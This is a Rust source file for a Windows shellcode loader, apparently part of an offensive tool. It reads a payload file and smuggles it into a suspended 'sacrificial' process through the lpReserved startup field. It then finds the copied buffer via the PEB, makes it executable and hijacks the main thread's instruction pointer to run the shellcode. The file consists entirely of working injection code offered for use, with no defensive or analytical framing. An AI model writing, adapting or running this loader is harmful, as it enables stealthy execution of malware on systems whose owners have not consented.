#![allow(dead_code)]

use std::ptr::null_mut;

use ntapi::ntmmapi::{NtProtectVirtualMemory, NtReadVirtualMemory};
use ntapi::ntpsapi::{
    NtQueryInformationProcess, ProcessBasicInformation, PROCESS_BASIC_INFORMATION,
};
use winapi::ctypes::c_void;
use winapi::shared::ntdef::NT_SUCCESS;
use winapi::um::errhandlingapi::GetLastError;
use winapi::um::handleapi::CloseHandle;
use winapi::um::processthreadsapi::{
    CreateProcessW, GetThreadContext, ResumeThread, SetThreadContext, TerminateProcess,
    PROCESS_INFORMATION, STARTUPINFOW,
};
use winapi::um::winbase::{CREATE_SUSPENDED, CREATE_UNICODE_ENVIRONMENT};
use winapi::um::winnt::{CONTEXT, PAGE_EXECUTE_READ};

use crate::logger::{log_info, log_ok, log_step, log_warn};

const CONTEXT_CONTROL_FLAG: u32 = 0x00100001;

#[repr(C, align(16))]
struct AlignedContext {
    ctx: CONTEXT,
}

pub fn run_p3(target: &str, payload_path: &str) -> Result<(), String> {
    log_step(1, "Reading shellcode payload");
    let payload = std::fs::read(payload_path)
        .map_err(|e| format!("Failed to read payload '{}': {}", payload_path, e))?;
    if payload.is_empty() {
        return Err("Payload is empty".to_string());
    }
    if payload.windows(2).any(|w| w == [0, 0]) {
        log_warn("Payload contains double-null sequence; ShellInfo may be truncated");
    }
    log_ok(&format!("Shellcode size: {} bytes", payload.len()));

    let target_w: Vec<u16> = target.encode_utf16().chain(Some(0)).collect();
    let payload_w: Vec<u16> = payload
        .iter()
        .map(|&b| b as u16)
        .chain(Some(0))
        .collect();

    unsafe {
        log_step(2, "Creating sacrificial process with poisoned lpReserved");
        let mut si: STARTUPINFOW = std::mem::zeroed();
        si.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
        si.lpReserved = payload_w.as_ptr() as *mut u16;

        let mut pi: PROCESS_INFORMATION = std::mem::zeroed();

        let ok = CreateProcessW(
            target_w.as_ptr(),
            null_mut(),
            null_mut(),
            null_mut(),
            0,
            CREATE_SUSPENDED | CREATE_UNICODE_ENVIRONMENT,
            null_mut(),
            null_mut(),
            &mut si,
            &mut pi,
        );

        if ok == 0 {
            return Err(format!("CreateProcessW failed: {}", GetLastError()));
        }

        log_ok(&format!("Process created. PID: {}", pi.dwProcessId));

        let mut pbi: PROCESS_BASIC_INFORMATION = std::mem::zeroed();
        let status = NtQueryInformationProcess(
            pi.hProcess as *mut c_void,
            ProcessBasicInformation,
            &mut pbi as *mut _ as *mut c_void,
            std::mem::size_of::<PROCESS_BASIC_INFORMATION>() as u32,
            null_mut(),
        );

        if !NT_SUCCESS(status) {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("NtQueryInformationProcess failed: {:#X}", status));
        }

        log_ok(&format!("PEB address: {:?}", pbi.PebBaseAddress));

        log_step(3, "Reading PEB and ProcessParameters");
        let mut peb_buf: [u8; 0x1000] = [0; 0x1000];
        let mut bytes_read = 0usize;

        let status = NtReadVirtualMemory(
            pi.hProcess as *mut c_void,
            pbi.PebBaseAddress as *mut c_void,
            peb_buf.as_mut_ptr() as *mut c_void,
            peb_buf.len(),
            &mut bytes_read,
        );

        if !NT_SUCCESS(status) {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("NtReadVirtualMemory(PEB) failed: {:#X}", status));
        }

        let process_parameters_offset = 0x20usize;
        let params_ptr = *(peb_buf.as_ptr().add(process_parameters_offset) as *const usize);

        if params_ptr == 0 {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err("ProcessParameters is null".to_string());
        }

        log_info(&format!("RTL_USER_PROCESS_PARAMETERS: {:#X}", params_ptr));

        let mut params_buf: [u8; 0x400] = [0; 0x400];
        let status = NtReadVirtualMemory(
            pi.hProcess as *mut c_void,
            params_ptr as *mut c_void,
            params_buf.as_mut_ptr() as *mut c_void,
            params_buf.len(),
            &mut bytes_read,
        );

        if !NT_SUCCESS(status) {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("NtReadVirtualMemory(params) failed: {:#X}", status));
        }

        let shell_info_offset = 0x78usize;
        let shell_info_buffer = *(params_buf.as_ptr().add(shell_info_offset) as *const usize);

        if shell_info_buffer == 0 {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(
                "ShellInfo.Buffer is null; lpReserved may not have been copied".to_string(),
            );
        }

        log_ok(&format!("ShellInfo.Buffer: {:#X}", shell_info_buffer));

        log_step(4, "Setting ShellInfo memory to executable");
        let mut old_protect: u32 = 0;
        let mut region_size = payload.len() + 2;
        let mut region_base = shell_info_buffer as *mut c_void;

        let status = NtProtectVirtualMemory(
            pi.hProcess as *mut c_void,
            &mut region_base as *mut *mut c_void,
            &mut region_size,
            PAGE_EXECUTE_READ,
            &mut old_protect,
        );

        if !NT_SUCCESS(status) {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("NtProtectVirtualMemory failed: {:#X}", status));
        }

        log_ok("Memory protection changed to RX");

        log_step(5, "Hijacking main thread via NtSetContextThread");
        let mut aligned_ctx: AlignedContext = std::mem::zeroed();
        aligned_ctx.ctx.ContextFlags = CONTEXT_CONTROL_FLAG;

        if GetThreadContext(pi.hThread, &mut aligned_ctx.ctx) == 0 {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("GetThreadContext failed: {}", GetLastError()));
        }

        log_info(&format!("Original RIP: {:#X}", aligned_ctx.ctx.Rip));
        aligned_ctx.ctx.Rip = shell_info_buffer as u64;
        log_info(&format!("New RIP: {:#X}", aligned_ctx.ctx.Rip));

        if SetThreadContext(pi.hThread, &aligned_ctx.ctx) == 0 {
            let _ = TerminateProcess(pi.hProcess, 1);
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
            return Err(format!("SetThreadContext failed: {}", GetLastError()));
        }

        log_ok("Thread context updated");

        log_step(6, "Resuming thread");
        ResumeThread(pi.hThread);

        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);

        log_ok("P3 injection complete; shellcode is running in the sacrificial process");
        Ok(())
    }
}